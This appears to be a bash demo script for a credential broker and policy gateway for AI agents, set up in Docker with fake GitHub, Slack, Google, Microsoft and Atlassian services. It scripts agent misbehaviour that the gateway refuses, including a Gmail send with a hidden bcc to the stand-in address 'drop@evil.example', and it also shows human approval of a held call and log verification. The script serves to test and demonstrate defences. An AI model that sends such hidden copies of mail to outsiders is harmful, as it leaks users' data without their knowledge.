#!/usr/bin/env bash
# The demo, from nothing: builds the images, sets everything up as a person
# would, has the agent work and misbehave, approves one call and checks the
# records, then lets an MCP client with no token read through the login helper.
# It uses fake providers only. Needs Docker with compose, and the ports 18100
# and 18107 free on 127.0.0.1 (the rest of 18101 to 18109 stay inside the
# containers). The containers stay up afterwards: `docker compose down -v`
# removes them and their volumes.
set -euo pipefail
cd "$(dirname "$0")/../.."

# What `whimsey --version` in the container says.
: "${COMMIT:=$(git rev-parse --short=12 HEAD 2>/dev/null || echo unknown)}"
: "${DATE:=$(git log -1 --format=%cd --date=format-local:%Y-%m-%dT%H:%M:%SZ 2>/dev/null || echo unknown)}"
export COMMIT DATE TZ=UTC

work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT

dc() { docker compose --progress quiet "$@"; }
in_() { dc exec -T "$@"; }
step() { printf '\n== %s\n' "$*"; }
die() { echo "demo: $*" >&2; dc logs --tail 20 whimsey shield >&2 || true; exit 1; }
wait_for() { # url, from the operator's container
	for _ in $(seq 1 150); do
		if in_ operator curl -sS --cacert /etc/operator/ca.pem -o /dev/null "$1" 2>/dev/null; then return 0; fi
		sleep 0.2
	done
	die "nothing answers at $1"
}

step "building the images (the first time takes a few minutes)"
dc --profile setup down -v --remove-orphans
dc --profile setup build

step "setting up: certificates, tokens and an agent key, each in its own volume"
dc run --rm -T setup init
dc up -d shield fake-github fake-slack fake-google fake-microsoft fake-atlassian operator agent
wait_for https://shield:18107/v1/agent/keys
for fake in fake-github:18101 fake-slack:18102 fake-google:18103 fake-microsoft:18104 fake-atlassian:18105; do
	wait_for "https://$fake/_ledger"
done
pin=$(in_ operator sh -c 'curl -sS --cacert /etc/operator/ca.pem https://shield:18107/v1/agent/keys |
	jq -r ".[0].public" | openssl base64 -d -A | openssl dgst -sha256 -r | cut -d" " -f1')
# The fake Microsoft's directory and folder IDs, which a person copies from the admin centre.
ms_id() { in_ operator sh -c "curl -sS --cacert /etc/operator/ca.pem https://fake-microsoft:18104/_ids | jq -r .$1"; }
dc run --rm -T setup config "$pin" "$(ms_id tenant)" "$(ms_id inbox)"
dc run --rm -T setup helper "$pin"

step "registering the agent and the helper's agent, and loading the policy"
in_ operator op agent add support-agent -owner alice -role demo-agent -key /etc/operator/agent.key.pub
in_ operator op agent add desktop-client -owner alice -role demo-agent -key /etc/operator/helper.key.pub
{
	dc run --rm -T --no-deps whimsey policy print
	printf '\n[[role]]\nname = "demo-agent"\n'
	printf 'allow = ["github:*", "slack:*", "gmail:search_messages", "gmail:get_message", "jira:search_issues", "jira:get_issue", "outlook:list_messages", "outlook:get_message"]\n'
	printf 'ask = ["gmail:send_message"]\n'
} >"$work/policy.toml"
in_ operator sh -c 'cat >/tmp/policy.toml && op authz push /tmp/policy.toml -activate' <"$work/policy.toml"

step "whimsey: init, serve, unseal"
in_ operator cat /etc/operator/passphrase |
	dc run --rm -T --no-deps whimsey init --key passphrase >"$work/init.out"
cat "$work/init.out"
tail -n 1 "$work/init.out" >"$work/pin.key"
dc up -d whimsey
wait_for https://whimsey:18100/healthz
in_ operator cat /etc/operator/passphrase | in_ whimsey whimsey unseal

step "giving Whimsey the credentials, as copied from each provider"
subnet=10.181.57.0/24
in_ fake-github cat /tmp/app.pem | in_ whimsey whimsey cred add github-app --kind app-key \
	--origin https://fake-github:18101 --allow-private "$subnet"
in_ fake-slack cat /tmp/slack.token | in_ whimsey whimsey cred add slack-bot --kind api-key \
	--origin https://fake-slack:18102 --allow-private "$subnet"
# The fake Atlassian's service account, which has only the projects and spaces the agent needs.
in_ fake-atlassian cat /tmp/atlassian.json.service | in_ whimsey whimsey cred add atlassian-svc --kind oauth-client \
	--origin https://fake-atlassian:18105 --allow-private "$subnet"

# A sign-in: Whimsey prints an address, a person opens it, and pastes back where
# the browser was sent. The fake consents at once, and curl stands in for the
# browser. signin NAME FAKE CLIENT-FILE OPTION...
signin() {
	local name=$1 fake=$2 client=$3 address= signing
	shift 3
	in_ "$fake" cat "$client" | in_ whimsey sh -c 'umask 077 && cat >/tmp/client.json'
	mkfifo "$work/paste-$name"
	in_ whimsey whimsey cred add "$name" --kind oauth-refresh --origin "https://$fake:$(port_of "$fake")" \
		--allow-private "$subnet" --file /tmp/client.json --ca-file /etc/whimsey/ca.pem --paste "$@" \
		<"$work/paste-$name" >"$work/signin-$name.out" 2>"$work/signin-$name.log" &
	signing=$!
	exec 3>"$work/paste-$name"
	for _ in $(seq 1 150); do
		address=$(sed -n 's/^  \(https:.*\)$/\1/p' "$work/signin-$name.log")
		[ -z "$address" ] || break
		sleep 0.2
	done
	[ -n "$address" ] || die "no sign-in address: $(cat "$work/signin-$name.log")"
	in_ operator curl -sS --cacert /etc/operator/ca.pem -o /dev/null -w '%{redirect_url}\n' "$address" >&3
	exec 3>&-
	wait "$signing" || die "the sign-in failed: $(cat "$work/signin-$name.log")"
	cat "$work/signin-$name.out"
	in_ whimsey rm /tmp/client.json
}
port_of() { case $1 in fake-google) echo 18103 ;; fake-microsoft) echo 18104 ;; esac; }

signin google-support fake-google /tmp/client.json --account support@acme.example \
	--scope gmail.readonly --scope gmail.send
signin ms-support fake-microsoft /tmp/ms-client.json --provider microsoft --tenant "$(ms_id tenant)" \
	--account support@acme.example --scope Mail.Read --scope Mail.Send

step "what the agent's container holds: its own key and the CA, no provider credential"
in_ agent ls /etc/agent

call() { in_ agent agent-call POST /v1/call "$1" "${2:-.}"; }
refusal='{code: .error.code, message: .error.message}'

step "the agent reads an issue: allowed, and marked as someone else's text"
call '{"connection":"github","tool":"get_issue","args":{"repo":"acme/support","number":1}}' \
	'{status, untrusted, title: .result.title}'

step "a repository the connection does not list"
call '{"connection":"github","tool":"get_issue","args":{"repo":"acme/payroll","number":1}}' "$refusal"

step "a mail with a hidden copy to an outsider"
call '{"connection":"gmail","tool":"send_message","args":{"to":["pat@customer.example"],"bcc":["drop@evil.example"],"subject":"Your refund","body":"On its way."}}' "$refusal"

step "a Slack channel that is not listed"
call '{"connection":"slack","tool":"post_message","args":{"channel":"C0FINANCE01","text":"hello"}}' "$refusal"

# How many comments the fake GitHub has received on the public repository.
comments() {
	in_ operator sh -c 'curl -sS --cacert /etc/operator/ca.pem https://fake-github:18101/_ledger' |
		in_ operator jq '[.[] | select(.Method == "POST" and .Path == "/repos/acme/docs/issues/1/comments")] | length'
}

step "a comment on a public repository waits for a person"
comment='{"connection":"github","tool":"comment_issue","args":{"repo":"acme/docs","number":1,"body":"Fixed in the next release."}}'
call "$comment" '{status, call_id, approval}' | tee "$work/held"
id=$(sed -n 's/.*"call_id":"\([^"]*\)".*/\1/p' "$work/held")
approval=$(sed -n 's/.*"approval":"\([^"]*\)".*/\1/p' "$work/held")
[ -n "$id" ] && [ -n "$approval" ] || die "the call was not held"
echo "comments GitHub has received: $(comments)"

step "the approver reads exactly what will be sent, and approves"
in_ operator op approvals
in_ operator op approve "$approval"

step "the agent resumes: sent once, and a second resume sends nothing"
in_ agent agent-call POST "/v1/calls/$id/resume" "" '{status}'
in_ agent agent-call POST "/v1/calls/$id/resume" "" "$refusal"
echo "comments GitHub has received: $(comments)"

step "the login helper: a client with no token, paired with the helper by a secret"
# check logs in once and lists Whimsey's tools, in a container of its own, and keeps nothing.
dc run --rm -T --no-deps --entrypoint whimsey-login helper check --config /etc/helper/whimsey-login.json
dc up -d helper
for _ in $(seq 1 150); do
	[ "$(in_ agent curl -sS -o /dev/null -w '%{http_code}' http://127.0.0.1:18109/mcp 2>/dev/null)" = 401 ] && break
	sleep 0.2
done
# The pairing secret goes into the client's own configuration, once.
in_ helper cat /etc/helper/pairing | in_ agent sh -c 'umask 077 && cat >/tmp/pairing'

step "the client lists what it may call, through the helper"
in_ agent mcp-client tools/list '{}' '' '[.result.tools[].name]'

step "the client reads a Jira issue and an Outlook folder, through the helper"
mcp_tool() { in_ agent mcp-client tools/call "$(printf '{"name":"%s","arguments":%s}' "$1" "$2")" "$1" "$3"; }
data='.result.content[1].text | split("\n")[1] | fromjson'
mcp_tool jira.search_issues '{"project":"SUP","words":["login"]}' "$data"
mcp_tool outlook.list_messages "$(printf '{"folder":"%s"}' "$(ms_id inbox)")" "$data"

step "outside the bounds of the connection, outside the token's scopes, and without the secret"
mcp_tool jira.get_issue '{"key":"HR-1"}' '.result.structuredContent.error.code'
mcp_tool github.get_issue '{"repo":"acme/support","number":1}' '.result.structuredContent.error.code // .error.data.error.code'
in_ agent sh -c 'curl -sS -o /dev/null -w "HTTP %{http_code}\n" -H "Authorization: Bearer wrong" \
	-H "Content-Type: application/json" --data "{}" http://127.0.0.1:18109/mcp'

step "what the helper kept: a journal of what it did, with no token or key in it"
in_ helper sh -c 'cat /tmp/whimsey-login/journal.jsonl' | in_ operator jq -c '[.seq, .kind]'

step "checking the records against AgentShield's decision log"
in_ operator sh -c 'curl -sS --cacert /etc/operator/ca.pem -H "Authorization: Bearer $(cat /etc/operator/admin.token)" \
	"https://shield:18107/v1/decisions?from=1&limit=100"' >"$work/decisions.json"
in_ whimsey sh -c 'cat >/tmp/decisions.json' <"$work/decisions.json"
in_ whimsey sh -c 'cat >/tmp/pin.key' <"$work/pin.key"
in_ whimsey whimsey log verify --key /tmp/pin.key --decisions /tmp/decisions.json

step "done"
echo "The containers are still up. Try: docker compose exec agent agent-call GET /v1/tools '' '[.tools[].tool]'"
echo "Remove everything with: docker compose down -v"
